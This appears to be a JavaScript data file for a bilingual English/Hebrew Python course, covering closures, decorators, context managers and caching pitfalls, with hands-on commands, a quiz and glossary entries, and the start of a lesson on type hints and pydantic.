      h: { en: "Closures: the function remembers the variable, not the value", he: "Closures: הפונקציה זוכרת את המשתנה, לא את הערך" },
      body: {
        en: `<p>A <strong>closure</strong> is a nested function that uses variables of the function around it. It captures the <em>variable</em> itself (Python keeps it in an object called a cell), and not the value the variable had when the function was defined. The value is looked up when the inner function <em>runs</em>. Try to guess what the first loop prints:</p>
<pre>handlers = [lambda: print(env) for env in ["dev", "staging", "prod"]]
for h in handlers: h()
# prod
# prod
# prod      &lt;- all three closures share the one loop variable 'env'

# Fix 1: bind now via a default argument (evaluated at definition time)
handlers = [lambda env=env: print(env) for env in ["dev", "staging", "prod"]]
# Fix 2: functools.partial
from functools import partial
handlers = [partial(print, env) for env in ["dev", "staging", "prod"]]</pre>
<p>By the time the handlers run, the loop is over and <code>env</code> is <code>"prod"</code>, and all three look at the same variable. Both fixes work by saving the value early: a default argument is evaluated at definition time, and <code>partial</code> stores its argument at once.</p>
<p>In real code the bug usually comes with threads and callbacks. <code>for host in hosts: pool.submit(lambda: ssh(host))</code> may SSH into the last host several times and skip others. Pass the argument explicitly: <code>pool.submit(ssh, host)</code>.</p>
<p>Reading an outer variable just works. To <em>assign</em> to it you need <code>nonlocal</code>, or <code>global</code> for a variable of the module:</p>
<pre>def make_counter():
    n = 0
    def inc():
        nonlocal n
        n += 1
        return n
    return inc</pre>
<p>Without <code>nonlocal</code>, the assignment would make <code>n</code> a new local variable, and reading it first would raise <code>UnboundLocalError</code>. Now you have a function that builds and returns another function with memory. That's all a decorator is.</p>`,
        he: `<p><strong>closure</strong> היא פונקציה מקוננת שמשתמשת במשתנים של הפונקציה שעוטפת אותה. היא תופסת את ה-<em>משתנה</em> עצמו (Python שומר אותו באובייקט שנקרא cell), ולא את הערך שהיה לו כשהפונקציה הוגדרה. הערך נקרא רק כשהפונקציה הפנימית <em>רצה</em>. נסה לנחש מה הלולאה הראשונה מדפיסה:</p>
<pre>handlers = [lambda: print(env) for env in ["dev", "staging", "prod"]]
for h in handlers: h()
# prod
# prod
# prod      &lt;- all three closures share the one loop variable 'env'

# Fix 1: bind now via a default argument (evaluated at definition time)
handlers = [lambda env=env: print(env) for env in ["dev", "staging", "prod"]]
# Fix 2: functools.partial
from functools import partial
handlers = [partial(print, env) for env in ["dev", "staging", "prod"]]</pre>
<p>כשה-handlers רצים הלולאה כבר נגמרה ו-<code>env</code> הוא <code>"prod"</code>, ושלושתם מסתכלים על אותו משתנה. שני התיקונים שומרים את הערך מוקדם: ברירת מחדל מחושבת בזמן ההגדרה, ו-<code>partial</code> שומר את הארגומנט שלו מיד.</p>
<p>בקוד אמיתי הבאג מגיע בדרך כלל עם threads ו-callbacks. השורה <code>for host in hosts: pool.submit(lambda: ssh(host))</code> עלולה להתחבר ב-SSH לשרת האחרון כמה פעמים ולדלג על אחרים. העבר את הארגומנט במפורש: <code>pool.submit(ssh, host)</code>.</p>
<p>קריאה של משתנה חיצוני פשוט עובדת. כדי <em>להשים</em> לתוכו צריך <code>nonlocal</code>, או <code>global</code> כשהמשתנה שייך למודול:</p>
<pre>def make_counter():
    n = 0
    def inc():
        nonlocal n
        n += 1
        return n
    return inc</pre>
<p>בלי <code>nonlocal</code>, ההשמה הייתה הופכת את <code>n</code> למשתנה מקומי חדש, וקריאה שלו לפני ההשמה הייתה זורקת <code>UnboundLocalError</code>. עכשיו יש לך פונקציה שבונה ומחזירה פונקציה אחרת עם זיכרון. decorator הוא לא יותר מזה.</p>`
      }
    },
    {
      h: { en: "Decorators: adding timing and retries without touching the function", he: "Decorators: להוסיף מדידת זמן ו-retry בלי לגעת בפונקציה" },
      body: {
        en: `<p>Writing <code>@deco</code> above <code>def f</code> means <code>f = deco(f)</code>. A decorator takes a function and returns a function, usually one that wraps the original. The next sample has two of them. <code>timed</code> is the basic shape. <code>retry</code> takes options, so it needs one more layer:</p>
<pre>import functools, logging, random, time
log = logging.getLogger(__name__)

def timed(fn):
    @functools.wraps(fn)
    def wrapper(*args, **kwargs):
        t0 = time.perf_counter()
        try:
            return fn(*args, **kwargs)
        finally:
            log.info("%s took %.1f ms", fn.__qualname__, (time.perf_counter() - t0) * 1000)
    return wrapper

def retry(*, attempts=5, base=0.2, cap=10.0, on=(ConnectionError, TimeoutError)):
    """Parameterized: retry(...) returns the real decorator."""
    def deco(fn):
        @functools.wraps(fn)
        def wrapper(*args, **kwargs):
            for i in range(attempts):
                try:
                    return fn(*args, **kwargs)
                except on as e:
                    if i == attempts - 1:
                        raise
                    sleep = random.uniform(0, min(cap, base * 2 ** i))   # full jitter
                    log.warning("%s failed (%s), retry %d in %.2fs", fn.__name__, e, i + 1, sleep)
                    time.sleep(sleep)
        return wrapper
    return deco

@retry(attempts=4, on=(ConnectionError,))
@timed
def fetch_instance_metadata(): ...</pre>
<p>In <code>retry</code>, the outer function takes the options and returns the real decorator. The decorator takes the function and returns the wrapper. The wrapper takes the arguments of each call and runs the loop. The waiting time doubles on each attempt up to <code>cap</code>, and picking a random value below it ("full jitter") stops many clients from retrying at the same moment.</p>
<p>Both wrappers use <code>functools.wraps</code>, and so should you. It copies <code>__name__</code>, <code>__doc__</code>, <code>__module__</code> and <code>__qualname__</code>, and sets <code>__wrapped__</code>. Without it, logs, metric labels, pytest, debuggers and the signature inspection of FastAPI/Typer all see a function called <code>wrapper</code>.</p>
<p>Three things to check when you use such a decorator:</p>
<ul>
<li><strong>Order.</strong> Decorators apply from the bottom up. Here every attempt is timed separately. Swap the two lines, and you time the whole retry loop.</li>
<li><strong>What you retry.</strong> Only idempotent operations, only on transient errors, with exponential backoff, jitter and a total cap. In production prefer a maintained library (<code>tenacity</code>, <code>stamina</code>) or the client's own retry settings (boto3, urllib3 <code>Retry</code>).</li>
<li><strong>Async.</strong> A coroutine function needs an <code>async def wrapper</code> that uses <code>await</code> and <code>asyncio.sleep</code>. A sync wrapper only returns the coroutine, and nothing is ever retried.</li>
</ul>
<p>A decorator wraps a whole function. When only a few lines need something to happen before and after them, there is <code>with</code>.</p>`,
        he: `<p>הכתיבה <code>@deco</code> מעל <code>def f</code> פירושה <code>f = deco(f)</code>. decorator מקבל פונקציה ומחזיר פונקציה, בדרך כלל כזאת שעוטפת את המקורית. בדוגמה הבאה יש שניים. <code>timed</code> הוא הצורה הבסיסית. <code>retry</code> מקבל אפשרויות, ולכן הוא צריך שכבה נוספת:</p>
<pre>import functools, logging, random, time
log = logging.getLogger(__name__)

def timed(fn):
    @functools.wraps(fn)
    def wrapper(*args, **kwargs):
        t0 = time.perf_counter()
        try:
            return fn(*args, **kwargs)
        finally:
            log.info("%s took %.1f ms", fn.__qualname__, (time.perf_counter() - t0) * 1000)
    return wrapper

def retry(*, attempts=5, base=0.2, cap=10.0, on=(ConnectionError, TimeoutError)):
    """Parameterized: retry(...) returns the real decorator."""
    def deco(fn):
        @functools.wraps(fn)
        def wrapper(*args, **kwargs):
            for i in range(attempts):
                try:
                    return fn(*args, **kwargs)
                except on as e:
                    if i == attempts - 1:
                        raise
                    sleep = random.uniform(0, min(cap, base * 2 ** i))   # full jitter
                    log.warning("%s failed (%s), retry %d in %.2fs", fn.__name__, e, i + 1, sleep)
                    time.sleep(sleep)
        return wrapper
    return deco

@retry(attempts=4, on=(ConnectionError,))
@timed
def fetch_instance_metadata(): ...</pre>
<p>ב-<code>retry</code>, הפונקציה החיצונית מקבלת את האפשרויות ומחזירה את ה-decorator האמיתי. ה-decorator מקבל את הפונקציה ומחזיר את ה-wrapper. ה-wrapper מקבל את הארגומנטים של כל קריאה ומריץ את הלולאה. זמן ההמתנה מוכפל בכל ניסיון עד <code>cap</code>, ובחירה של ערך אקראי מתחתיו ("full jitter") מונעת מהרבה clients לנסות שוב באותו רגע.</p>
<p>שני ה-wrappers משתמשים ב-<code>functools.wraps</code>, וכך כדאי לעשות תמיד. הוא מעתיק את <code>__name__</code>, <code>__doc__</code>, <code>__module__</code> ו-<code>__qualname__</code>, וקובע את <code>__wrapped__</code>. בלעדיו, הלוגים, התוויות של metrics, ה-debuggers, pytest וגם בדיקת החתימה של FastAPI ו-Typer רואים כולם פונקציה בשם <code>wrapper</code>.</p>
<p>שלושה דברים לבדוק כשמשתמשים ב-decorator כזה:</p>
<ul>
<li><strong>הסדר.</strong> decorators מופעלים מלמטה למעלה. כאן כל ניסיון נמדד בנפרד. אם תחליף בין שתי השורות, תמדוד את כל לולאת ה-retry.</li>
<li><strong>על מה עושים retry.</strong> רק על פעולות idempotent, רק על שגיאות זמניות, עם exponential backoff ו-jitter ותקרה כוללת. בפרודקשן עדיפה ספרייה מתוחזקת (<code>tenacity</code>, <code>stamina</code>) או הגדרות ה-retry של ה-client עצמו (boto3, ה-<code>Retry</code> של urllib3).</li>
<li><strong>async.</strong> פונקציית coroutine צריכה <code>async def wrapper</code> שמשתמש ב-<code>await</code> וב-<code>asyncio.sleep</code>. wrapper סינכרוני רק מחזיר את ה-coroutine, ושום retry לא קורה.</li>
</ul>
<p>decorator עוטף פונקציה שלמה. כשרק כמה שורות צריכות שמשהו יקרה לפניהן ואחריהן, יש <code>with</code>.</p>`
      }
    },
    {
      h: { en: "Cleaning up for sure, and remembering results", he: "לנקות בוודאות, ולזכור תוצאות" },
      body: {
        en: `<p><code>with</code> calls <code>__enter__</code>, runs the block, and always calls <code>__exit__(exc_type, exc, tb)</code>, even when the block raises or returns early. You rarely need to write that class yourself. <code>contextlib.contextmanager</code> turns a generator into a context manager: the code before <code>yield</code> is the entry, and the code after it is the exit.</p>
<p>There is one trap. If the block raises, the exception appears at the <code>yield</code> line, so cleanup code must sit in a <code>finally</code> or an <code>except</code>, or it's skipped. Look for that in <code>atomic_write</code>, which never leaves a half-written file:</p>
<pre>from contextlib import contextmanager, ExitStack
import os, tempfile, time

@contextmanager
def atomic_write(path, mode="w"):
    d = os.path.dirname(os.path.abspath(path))
    fd, tmp = tempfile.mkstemp(dir=d)            # same filesystem -&gt; atomic rename
    try:
        with os.fdopen(fd, mode) as f:
            yield f
            f.flush(); os.fsync(f.fileno())
        os.replace(tmp, path)                    # readers see old or new, never half
    except BaseException:
        os.unlink(tmp)
        raise

with atomic_write("/etc/myapp/config.json") as f:
    f.write(rendered)

# A variable number of resources: ExitStack closes all of them, in reverse order
with ExitStack() as stack:
    files = [stack.enter_context(open(p)) for p in paths]
    stack.callback(log.info, "all files closed")</pre>
<p>If anything fails, the temporary file is deleted and the old config stays as it was. <code>ExitStack</code>, at the end of the sample, solves another problem: when you don't know in advance how many resources you'll open, it collects them and closes all of them in reverse order.</p>
<p>Other context managers worth knowing are <code>contextlib.suppress(FileNotFoundError)</code>, <code>contextlib.chdir</code> (3.11+), <code>threading.Lock()</code>, <code>tempfile.TemporaryDirectory()</code>, and <code>asynccontextmanager</code> with <code>async with</code>.</p>
<p>The last tool here is a decorator you get for free. <strong><code>functools.lru_cache(maxsize=1024)</code></strong> and <strong><code>functools.cache</code></strong> (no limit, 3.9+) remember results by argument. They are one line to add, and they fail in ways that take a week to notice:</p>
<ul>
<li>The arguments must be hashable, so no dicts or lists.</li>
<li><code>@cache</code> on a function that keeps getting new arguments (user ids, URLs) is a memory leak.</li>
<li>On a method, <code>self</code> is part of the key, so the cache keeps every instance alive. Use <code>functools.cached_property</code> for a value per instance, or cache a function of the module.</li>
<li>There is no TTL. Cached config, tokens and DNS answers go stale, and expired credentials that were cached forever are a classic 3 a.m. incident.</li>
<li>The cache belongs to one process, so 9 gunicorn workers have 9 of them. Callers also share the returned object, which matters if it's mutable.</li>
</ul>
<p>To see how a cache behaves, call <code>f.cache_info()</code>, which returns <code>CacheInfo(hits=..., misses=..., maxsize=..., currsize=...)</code>. Clear it with <code>f.cache_clear()</code>, also between tests.</p>
<p>So the log task ended without a bigger machine: a few small generators, and a Counter that pulls one line at a time. What to remember is that <code>yield</code> is a pause button, a closure keeps the variable and not its value, and <code>with</code> is a promise to clean up. When one core isn't enough for the 50 GB, continue to <a href="#/lesson/py-gil-free-threading">the GIL and free-threading</a>. Pausing functions is also the idea behind <a href="#/lesson/py-asyncio-deep">asyncio</a>.</p>`,
        he: `<p><code>with</code> קורא ל-<code>__enter__</code>, מריץ את הבלוק, ותמיד קורא ל-<code>__exit__(exc_type, exc, tb)</code>, גם כשהבלוק זורק או עושה return מוקדם. כמעט אף פעם לא צריך לכתוב את המחלקה הזאת לבד. <code>contextlib.contextmanager</code> הופך generator ל-context manager: הקוד לפני ה-<code>yield</code> הוא הכניסה, והקוד אחריו הוא היציאה.</p>
<p>יש מלכודת אחת. אם הבלוק זורק, ה-exception מופיע בשורה של ה-<code>yield</code>, ולכן קוד הניקוי חייב לשבת ב-<code>finally</code> או ב-<code>except</code>, אחרת מדלגים עליו. חפש את זה ב-<code>atomic_write</code>, שאף פעם לא משאיר קובץ כתוב למחצה:</p>
<pre>from contextlib import contextmanager, ExitStack
import os, tempfile, time

@contextmanager
def atomic_write(path, mode="w"):
    d = os.path.dirname(os.path.abspath(path))
    fd, tmp = tempfile.mkstemp(dir=d)            # same filesystem -&gt; atomic rename
    try:
        with os.fdopen(fd, mode) as f:
            yield f
            f.flush(); os.fsync(f.fileno())
        os.replace(tmp, path)                    # readers see old or new, never half
    except BaseException:
        os.unlink(tmp)
        raise

with atomic_write("/etc/myapp/config.json") as f:
    f.write(rendered)

# A variable number of resources: ExitStack closes all of them, in reverse order
with ExitStack() as stack:
    files = [stack.enter_context(open(p)) for p in paths]
    stack.callback(log.info, "all files closed")</pre>
<p>אם משהו נכשל, הקובץ הזמני נמחק וה-config הישן נשאר כמו שהיה. ה-<code>ExitStack</code> שבסוף הדוגמה פותר בעיה אחרת: כשלא יודעים מראש כמה משאבים ייפתחו, הוא אוסף אותם וסוגר את כולם בסדר הפוך.</p>
<p>עוד context managers שכדאי להכיר: <code>contextlib.suppress(FileNotFoundError)</code>, <code>contextlib.chdir</code> (מגרסה 3.11), <code>threading.Lock()</code>, <code>tempfile.TemporaryDirectory()</code>, ו-<code>asynccontextmanager</code> יחד עם <code>async with</code>.</p>
<p>הכלי האחרון כאן הוא decorator מוכן. <strong><code>functools.lru_cache(maxsize=1024)</code></strong> ו-<strong><code>functools.cache</code></strong> (בלי הגבלה, מגרסה 3.9) זוכרים תוצאות לפי הארגומנטים. מוסיפים אותם בשורה אחת, והם נכשלים בדרכים שלוקח שבוע לשים לב אליהן:</p>
<ul>
<li>הארגומנטים חייבים להיות hashable, כלומר בלי dicts ו-lists.</li>
<li><code>@cache</code> על פונקציה שמקבלת כל הזמן ארגומנטים חדשים (user ids, URLs) הוא דליפת זיכרון.</li>
<li>במתודה, <code>self</code> הוא חלק מהמפתח, ולכן ה-cache מחזיק כל מופע בחיים. לערך אחד לכל מופע השתמש ב-<code>functools.cached_property</code>, או שים cache על פונקציה ברמת המודול.</li>
<li>אין TTL. config, tokens ותשובות DNS שנשמרו מתיישנים, ו-credentials שפגו ונשארו ב-cache לנצח הם תקלה קלאסית של 3 בלילה.</li>
<li>ה-cache שייך ל-process אחד, ולכן ל-9 workers של gunicorn יש 9 כאלה. הקוראים גם חולקים את האובייקט שחוזר, וזה חשוב אם הוא mutable.</li>
</ul>
<p>כדי לראות איך cache מתנהג קוראים ל-<code>f.cache_info()</code>, שמחזיר <code>CacheInfo(hits=..., misses=..., maxsize=..., currsize=...)</code>. מנקים אותו עם <code>f.cache_clear()</code>, גם בין בדיקות.</p>
<p>משימת הלוגים נגמרה בלי מכונה גדולה יותר: כמה generators קטנים, ו-Counter שמושך שורה אחת בכל פעם. מה לזכור: <code>yield</code> הוא כפתור pause, closure שומרת את המשתנה ולא את הערך שלו, ו-<code>with</code> הוא הבטחה לנקות. כשליבה אחת לא מספיקה ל-50 GB, המשך לשיעור על <a href="#/lesson/py-gil-free-threading">ה-GIL ו-free-threading</a>. פונקציות שיודעות לעצור באמצע הן גם הרעיון שמאחורי <a href="#/lesson/py-asyncio-deep">asyncio</a>.</p>`
      }
    }
  ],
  diagram: "lazy pipeline: each next() pulls ONE item through the whole chain\n\n  files ──▶ read_lines() ──▶ parse() ──▶ errors_only() ──▶ Counter\n  50 GB      yield line      yield dict    yield if 5xx      top 10\n             (1 line)        (1 dict)      (filter)\n\nmemory: O(1 line + Counter)     vs  list at each stage: O(50 GB)\n\ndecorator layers:   retry(attempts=4)  ->  deco(fn)  ->  wrapper(*args, **kwargs)",
  handsOn: [
    { cmd: `python -c "fs=[lambda: i for i in range(3)]; print([f() for f in fs]); gs=[lambda i=i: i for i in range(3)]; print([g() for g in gs])"`, what: { en: "Reproduce the late-binding bug and its default-argument fix.", he: "שחזר את באג ה-late binding ואת התיקון עם ארגומנט ברירת מחדל." } },
    { cmd: `python -c "import sys; print(sys.getsizeof([x for x in range(10**6)]), sys.getsizeof(x for x in range(10**6)))"`, what: { en: "Compare the memory of a list comprehension and a generator expression over 1M items.", he: "השווה את הזיכרון של list comprehension מול generator expression על מיליון פריטים." } },
    { cmd: `python -c "m=map(str.upper,'ab'); print(list(m), list(m))"`, what: { en: "Iterators are one-pass: the second list() is empty.", he: "iterators הם חד-פעמיים: ה-list() השני ריק." } },
    { cmd: `python -c "import functools
@functools.lru_cache(maxsize=2)
def sq(x): return x*x
[sq(i) for i in (1,2,1,3,1)]; print(sq.cache_info())"`, what: { en: "See lru_cache hits, misses and evictions with maxsize=2.", he: "תראה hits, misses ופינויים של lru_cache עם maxsize=2." } },
    { cmd: `/usr/bin/time -v python -c "print(sum(1 for _ in open('/var/log/syslog', errors='replace')))" 2>&1 | grep -E "Maximum resident|^[0-9]"`, what: { en: "Count lines of a big file lazily and check that max RSS stays tiny (Linux).", he: "ספור שורות של קובץ גדול בעצלות ובדוק שה-RSS המקסימלי נשאר קטן (Linux)." } }
  ],
  mnemonic: {
    en: "Iter-Next-Stop. Yield is a pause button. Closures remember the variable, not the value. Wrap with wraps. With means finally.",
    he: "Iter-Next-Stop. yield הוא כפתור pause. closure זוכר את המשתנה, לא את הערך. עוטפים עם wraps. with פירושו finally."
  },
  pitfalls: [
    { en: "Iterating a generator, file or map() result twice. The second pass yields nothing and raises no error.", he: "לעבור פעמיים על generator, קובץ או תוצאה של map(). המעבר השני לא מחזיר כלום ולא זורק שגיאה." },
    { en: "Lambdas or threads created in a loop that reference the loop variable: they all see its final value. Bind it with a default argument, functools.partial, or pass it as an explicit argument.", he: "lambdas או threads שנוצרים בלולאה ומשתמשים במשתנה הלולאה: כולם רואים את הערך האחרון שלו. קשור אותו עם ארגומנט ברירת מחדל, עם functools.partial, או העבר אותו כארגומנט מפורש." },
    { en: "Writing a decorator without functools.wraps: every function is now called 'wrapper' in logs and metrics, and frameworks that inspect signatures (FastAPI, Typer, pytest fixtures) break.", he: "decorator בלי functools.wraps: עכשיו כל פונקציה נקראת 'wrapper' בלוגים וב-metrics, ו-frameworks שבודקים חתימות (FastAPI, Typer, fixtures של pytest) נשברים." },
    { en: "Using @cache or @lru_cache on methods or on functions with unbounded keys: instances are never freed and memory grows until the OOM killer arrives.", he: "@cache או @lru_cache על מתודות או על פונקציות עם אינסוף מפתחות: מופעים לא משתחררים לעולם והזיכרון גדל עד שה-OOM killer מגיע." }
  ],
  interview: [
    {
      q: { en: "How would you find the top 10 error paths in 50 GB of gzipped JSON logs on a box with 2 GB of RAM, in pure Python?", he: "איך תמצא את 10 ה-paths עם הכי הרבה שגיאות ב-50 GB של לוגי JSON דחוסים ב-gzip, על מכונה עם 2 GB של RAM, ב-Python טהור?" },
      a: { en: "Stream it with a generator pipeline: iterate files sorted by name, open each with gzip.open in text mode and yield lines (yield from f), parse with json.loads inside a generator that skips and counts malformed lines, filter status >= 500 with a generator expression, and feed paths into a collections.Counter. Memory is one line plus the Counter (bounded by distinct paths; normalize ids out of paths so cardinality stays low). To use more cores, process files in parallel with ProcessPoolExecutor, each returning its own Counter, then sum the Counters. Never call readlines() or build intermediate lists.", he: "streaming עם pipeline של generators: עוברים על הקבצים ממוינים לפי שם, פותחים כל אחד עם gzip.open במצב טקסט ומחזירים שורות (yield from f), מפענחים עם json.loads בתוך generator שמדלג על שורות פגומות וסופר אותן, מסננים status >= 500 עם generator expression, ומזינים את ה-paths ל-collections.Counter. הזיכרון הוא שורה אחת ועוד ה-Counter (שחסום במספר ה-paths השונים; מנרמלים ids מתוך ה-paths כדי שה-cardinality תישאר נמוכה). כדי לנצל עוד ליבות, מעבדים קבצים במקביל עם ProcessPoolExecutor, כל אחד מחזיר Counter משלו, ואז מחברים את ה-Counters. אף פעם לא readlines() ולא lists באמצע." }
    },
    {
      q: { en: "Write a decorator that retries a function with exponential backoff. What would you be careful about?", he: "כתוב decorator שעושה retry לפונקציה עם exponential backoff. ממה תיזהר?" },
      a: { en: "A three-layer parameterized decorator: retry(attempts, base, cap, on=exceptions) returns deco(fn), which returns a functools.wraps'd wrapper looping over attempts, catching only the listed transient exceptions, sleeping random.uniform(0, min(cap, base * 2**i)) (full jitter) and re-raising after the last attempt. Care points: only retry idempotent operations (or use idempotency keys); never catch broad Exception (you would retry bugs); cap total time so you stay inside the caller's deadline; log each retry with the attempt number; avoid retry storms when every layer retries (3 layers x 3 retries = 27 calls); write an async version with asyncio.sleep for coroutines; respect Retry-After on 429/503.", he: "decorator עם פרמטרים בשלוש שכבות: retry(attempts, base, cap, on=exceptions) מחזיר deco(fn), שמחזיר wrapper עטוף ב-functools.wraps שרץ בלולאה על הניסיונות, תופס רק את ה-exceptions הזמניים שהוגדרו, ישן random.uniform(0, min(cap, base * 2**i)) (full jitter) וזורק מחדש אחרי הניסיון האחרון. נקודות זהירות: retry רק לפעולות idempotent (או עם idempotency keys); אף פעם לא לתפוס Exception כללי (תעשה retry לבאגים); תקרה לזמן הכולל כדי להישאר בתוך ה-deadline של הקורא; לוג לכל retry עם מספר הניסיון; להימנע מסערת retries כשכל שכבה עושה retry (3 שכבות כפול 3 retries זה 27 קריאות); גרסת async עם asyncio.sleep ל-coroutines; לכבד Retry-After ב-429/503." }
    }
  ],
  quiz: [
    {
      q: { en: "What does <code>[lambda: i for i in range(3)]</code> return when you call each lambda?", he: "מה מחזירה כל lambda ב-[lambda: i for i in range(3)] כשקוראים לה?" },
      options: [ { en: "0, 1, 2", he: "0, 1, 2" }, { en: "2, 2, 2", he: "2, 2, 2" }, { en: "NameError", he: "NameError" }, { en: "0, 0, 0", he: "0, 0, 0" } ],
      answer: 1,
      explain: { en: "Closures capture the variable i, looked up when called; by then the loop finished with i == 2.", he: "closures תופסים את המשתנה i, שנבדק רק בזמן הקריאה; אז הלולאה כבר הסתיימה עם i == 2." }
    },
    {
      q: { en: "Why does a generator pipeline process a 50 GB file in constant memory?", he: "למה pipeline של generators מעבד קובץ של 50 GB בזיכרון קבוע?" },
      options: [ { en: "Generators compress data in RAM", he: "generators דוחסים מידע ב-RAM" }, { en: "Each next() pulls one item through every stage; nothing is materialized", he: "כל next() מושך פריט אחד דרך כל השלבים; שום דבר לא נשמר כולו בזיכרון" }, { en: "Python memory-maps the file automatically", he: "Python עושה memory-map לקובץ אוטומטית" }, { en: "The GIL limits memory usage", he: "ה-GIL מגביל את השימוש בזיכרון" } ],
      answer: 1,
      explain: { en: "Generators are lazy: only the current item (and each stage's suspended frame) exists at any moment.", he: "generators עצלים: בכל רגע קיים רק הפריט הנוכחי (וה-frame המושהה של כל שלב)." }
    },
    {
      q: { en: "What does functools.wraps do in a decorator?", he: "מה functools.wraps עושה בתוך decorator?" },
      options: [ { en: "Makes the function thread-safe", he: "הופך את הפונקציה ל-thread-safe" }, { en: "Copies __name__, __doc__, etc. to the wrapper and sets __wrapped__", he: "מעתיק __name__, __doc__ וכו' ל-wrapper וקובע __wrapped__" }, { en: "Caches the function's results", he: "שומר את התוצאות של הפונקציה ב-cache" }, { en: "Converts it to a coroutine", he: "הופך אותה ל-coroutine" } ],
      answer: 1,
      explain: { en: "Without it the wrapper hides the original identity from logs, metrics, docs and signature-inspecting frameworks.", he: "בלעדיו ה-wrapper מסתיר את הזהות המקורית מלוגים, metrics, תיעוד ו-frameworks שבודקים חתימות." }
    },
    {
      q: { en: "In a @contextmanager generator, where must cleanup code go so it runs when the with-block raises?", he: "ב-generator עם @contextmanager, איפה חייב להיות קוד הניקוי כדי שירוץ כשבלוק ה-with זורק?" },
      options: [ { en: "Before the yield", he: "לפני ה-yield" }, { en: "In a finally (or except) around the yield", he: "ב-finally (או except) סביב ה-yield" }, { en: "Anywhere after the yield", he: "בכל מקום אחרי ה-yield" }, { en: "In __del__", he: "ב-__del__" } ],
      answer: 1,
      explain: { en: "The exception is thrown into the generator at the yield point; plain code after yield never runs.", he: "ה-exception נזרק לתוך ה-generator בנקודת ה-yield; קוד רגיל אחרי ה-yield לא רץ בכלל." }
    }
  ],
  related: ["py-data-model", "py-asyncio-deep", "py-performance-memory", "py-stdlib-for-infra", "pr-design-patterns", "python-infra-toolbox"]
});

INFRA.glossary.push({ term: "Generator", track: "python", def: { en: "A function with yield that returns a lazy iterator; each next() resumes it until the next yield, so values are produced on demand in constant memory.", he: "פונקציה עם yield שמחזירה iterator עצל; כל next() ממשיך אותה עד ה-yield הבא, כך שערכים נוצרים לפי דרישה בזיכרון קבוע." }, lesson: "py-iterators-generators-decorators", aliases: ["generators", "yield", "generator expression"] });
INFRA.glossary.push({ term: "Iterator protocol", track: "python", def: { en: "The __iter__/__next__ contract behind every for loop: next() returns items until it raises StopIteration.", he: "החוזה של __iter__/__next__ שמאחורי כל לולאת for: next() מחזיר פריטים עד שהוא זורק StopIteration." }, lesson: "py-iterators-generators-decorators", aliases: ["iterator", "iterable"] });
INFRA.glossary.push({ term: "Closure", track: "python", def: { en: "A nested function that keeps references to variables of its enclosing scope; it captures the variable, not the value, which causes late-binding bugs in loops.", he: "פונקציה מקוננת ששומרת references למשתנים של ה-scope העוטף; היא תופסת את המשתנה ולא את הערך, וזה גורם לבאגים של late binding בלולאות." }, lesson: "py-iterators-generators-decorators", aliases: ["closures", "late binding"] });
INFRA.glossary.push({ term: "Context manager", track: "python", def: { en: "An object used with 'with' whose __enter__/__exit__ guarantee setup and cleanup (files, locks, transactions), even when the block raises.", he: "אובייקט שמשמש עם with, שה-__enter__ וה-__exit__ שלו מבטיחים הכנה וניקוי (קבצים, locks, טרנזקציות), גם כשהבלוק זורק." }, lesson: "py-iterators-generators-decorators", aliases: ["context managers", "contextmanager"] });

INFRA.lessons.push({
  id: "py-typing-validation",
  track: "python",
  order: 3,
  icon: "🏷️",
  level: 2,
  minutes: 17,
  title: { en: "Type Hints, Protocols, Dataclasses and Pydantic: Typing and Validation in Practice", he: "Type hints, Protocols, dataclasses ו-Pydantic: טיפוסים ו-validation בפועל" },
  tldr: {
    en: "Type hints are checked by tools (mypy, pyright) before runtime and ignored by the interpreter at runtime. Use them everywhere inside your code; at the boundaries where untrusted data enters (HTTP, env, files, queues) parse it once with pydantic into typed objects. Dataclasses for internal records, pydantic for external input, Protocol for 'anything with these methods'.",
    he: "Type hints נבדקים על ידי כלים (mypy, pyright) לפני הריצה, וה-interpreter מתעלם מהם בזמן ריצה. משתמשים בהם בכל מקום בתוך הקוד; בגבולות שבהם נכנס מידע לא אמין (HTTP, משתני סביבה, קבצים, תורים) מפענחים אותו פעם אחת עם pydantic לאובייקטים עם טיפוסים. dataclasses לרשומות פנימיות, pydantic לקלט חיצוני, ו-Protocol ל'כל דבר שיש לו את המתודות האלה'."
  },
  intro: {
    en: `<p>A teammate posts to your internal scaling API, and the service asks Kubernetes for 33 replicas. They wanted to double 3. You open the handler and find a function with a clear signature: <code>replicas: int</code>. The request carried <code>"3"</code>, a string, and Python was perfectly happy to double a string.</p>
<p>So what is a type hint worth, if it didn't stop this? A lot, once you know which job it does and which tool does the other job. By the end of this lesson you'll be able to let a checker find bugs before deploy, reject bad input at the door with one model, and add types to an old codebase without stopping the team.</p>`,
    he: `<p>מישהו מהצוות שולח בקשה ל-API הפנימי של ה-scaling, והשירות מבקש מ-Kubernetes 33 replicas. הכוונה הייתה להכפיל 3. אתה פותח את ה-handler ומוצא פונקציה עם חתימה ברורה: <code>replicas: int</code>. בבקשה הגיע <code>"3"</code>, מחרוזת, ול-Python לא הייתה שום בעיה להכפיל מחרוזת.</p>
<p>אז מה שווה type hint, אם הוא לא עצר את זה? הרבה, כשיודעים איזו עבודה הוא עושה ואיזה כלי עושה את העבודה השנייה. בסוף השיעור תדע לתת ל-checker למצוא באגים לפני ה-deploy, לדחות קלט לא תקין בכניסה עם model אחד, ולהוסיף טיפוסים לקוד ישן בלי לעצור את הצוות.</p>`
  },
  analogy: {
    en: "Type hints are the labels on cables in a server room: the electricians (mypy, pyright, your IDE) read them during the planning review and shout when someone plans to plug a 48V cable into a 12V port. But the labels do not stop anyone from physically plugging it in at 3 a.m. Pydantic is the fuse box at the building's entrance: every cable coming from outside gets measured once, and anything out of spec is rejected before it reaches the racks.",
    he: "Type hints הם התוויות על הכבלים בחדר השרתים: החשמלאים (mypy, pyright, ה-IDE שלך) קוראים אותן בסקירת התכנון וצועקים כשמישהו מתכנן לחבר כבל של 48V לשקע של 12V. אבל התוויות לא מונעות מאף אחד לחבר אותו פיזית ב-3 בלילה. Pydantic הוא לוח החשמל בכניסה לבניין: כל כבל שמגיע מבחוץ נמדד פעם אחת, וכל מה שלא עומד במפרט נדחה לפני שהוא מגיע לארונות."
  },
  sections: [
    {
      h: { en: "What a type hint does, and what it doesn't", he: "מה type hint עושה, ומה הוא לא עושה" },
      body: {
        en: `<p>Python stores annotations as metadata, in <code>f.__annotations__</code>, and otherwise <strong>ignores them at runtime</strong>. Here is the bug from the opening in two lines. Compare what the interpreter does with what mypy says:</p>
<pre>def scale(replicas: int) -&gt; int:
    return replicas * 2

scale("3")        # returns '33': no error at runtime
                  # mypy: error: Argument 1 to "scale" has incompatible type "str"; expected "int"  [arg-type]</pre>
